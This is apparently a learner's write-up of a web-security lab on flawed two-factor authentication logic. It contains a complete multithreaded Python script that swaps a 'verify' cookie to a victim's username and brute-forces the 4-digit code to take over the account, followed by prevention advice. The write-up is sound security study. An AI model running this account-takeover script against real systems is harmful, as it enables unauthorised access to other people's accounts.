---
topic: Authentication
level: Practitioner
time_spent: 20 min
date: 13th December, 2026
---
**Vulnerability:**
This lab's two-factor authentication is vulnerable due to its flawed logic.

**How I Solved it:**
- The credentials to our login is given and the username of the victim is also given.
- So First we log into our account using the 2FA and capture that perfect request.
- The logic was verifying the OTP against the username after the credentials verification.
- So I sent that captured request to the intruder and then changed the verification username to the victims username and then setup the payload to the OTP.
![](2FA%20broken%20logic.md_Attachments/Screenshot%20(131).png)

- As I dont have the burp suite professional license, the attack was throttling a lot and there was 10000 request to go through which would have taken days, so I wrote a python script which worked flawlessly and gave the output in mins.

![](2FA%20broken%20logic.md_Attachments/Screenshot%20(130).png)


**Payload:**
```
import re
import sys
import threading
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse

import requests


LAB = "https://0ae800d4047a419e813f165800dd00c6.web-security-academy.net"
ATTACKER_USER = "wiener"      # your own account (passes the first factor)
ATTACKER_PASS = "peter"
VICTIM = "carlos"             # whose 2FA code you brute-force (verify cookie)
WORKERS = 20                 # concurrent attempts


HOST = urlparse(LAB).hostname
found = threading.Event()
result = {}
_printed = 0
_lock = threading.Lock()

CSRF_RE = re.compile(r'name="csrf"\s+value="([^"]+)"')


def get_csrf(session: requests.Session, path: str):
    """Load a page and pull its csrf token out of the HTML."""
    r = session.get(LAB + path, timeout=15)
    m = CSRF_RE.search(r.text)
    return (m.group(1) if m else None), r


def attempt(i: int):
    if found.is_set():
        return
    code = f"{i:04d}"
    s = requests.Session()
    try:
        # 1. first factor as our own account
        csrf1, _ = get_csrf(s, "/login")
        s.post(LAB + "/login",
               data={"csrf": csrf1, "username": ATTACKER_USER, "password": ATTACKER_PASS},
               timeout=15)

        # 2. point the 2FA at the victim by swapping the verify cookie
        s.cookies.set("verify", VICTIM, domain=HOST, path="/")

        # 3. load carlos's 2FA page, refresh csrf
        csrf2, r2 = get_csrf(s, "/login2")
        if "login2" not in r2.url:
            return  # didn't reach the 2FA step

        # 4. submit the guess
        r3 = s.post(LAB + "/login2",
                    data={"csrf": csrf2, "mfa-code": code},
                    allow_redirects=False, timeout=15)

        if r3.status_code in (301, 302) and "my-account" in r3.headers.get("Location", ""):
            if not found.is_set():
                found.set()
                result["code"] = code
                result["session"] = s
                print(f"\n[+] Found MFA code: {code}")
    except requests.RequestException:
        pass  # transient network/proxy error on this guess; just move on
    finally:
        with _lock:
            global _printed
            _printed += 1
            if _printed % 50 == 0 and not found.is_set():
                sys.stdout.write(f"\rTried {_printed}/10000 ...")
                sys.stdout.flush()


def main():
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        for i in range(10000):
            if found.is_set():
                break
            ex.submit(attempt, i)

    if "code" in result:
        s = result["session"]
        r = s.get(LAB + "/my-account?id=" + VICTIM, timeout=15)
        print(f"[+] Logged in as {VICTIM}. /my-account -> {r.status_code} ({r.url})")
    else:
        print("\n[-] No valid code found. Check the LAB URL and that wiener:peter is valid.")


if __name__ == "__main__":
    main()
```

**How to prevent it:**
- **Root cause — don't let the client pick whose 2FA to check.** The second factor must be bound to the server-side session of the user who just passed the first factor. Which account is being verified comes from that session, never from a cookie, form field, or any other client-supplied value. Removing the `verify`-cookie trust alone stops the cross-account attack.
- **Rate-limit and lock the 2FA step.** Count failed code attempts per account server-side and lock/slow the 2FA challenge after a small number (e.g. 3–5) of failures. The brute force only works because 10,000 guesses are unlimited and cheap.
- **Make the code space expensive to guess.** A 4-digit code is only 10,000 possibilities. Use longer codes and, critically, make each one single-use and short-lived (TOTP-style, ~30s window), so a code expires long before it can be brute-forced and can't be reused.
- **Invalidate on abuse, don't just log out.** The lab already logs you out after a few failures — but that's trivially bypassed by re-authenticating. Tie the failure count to the target account (and ideally require a fresh first-factor + new code issuance), so re-login doesn't reset the attacker's budget.
- **Defence in depth:** alert/throttle on repeated 2FA failures, and don't leak via response differences (status, length, timing) whether a username or code was "closer" to correct.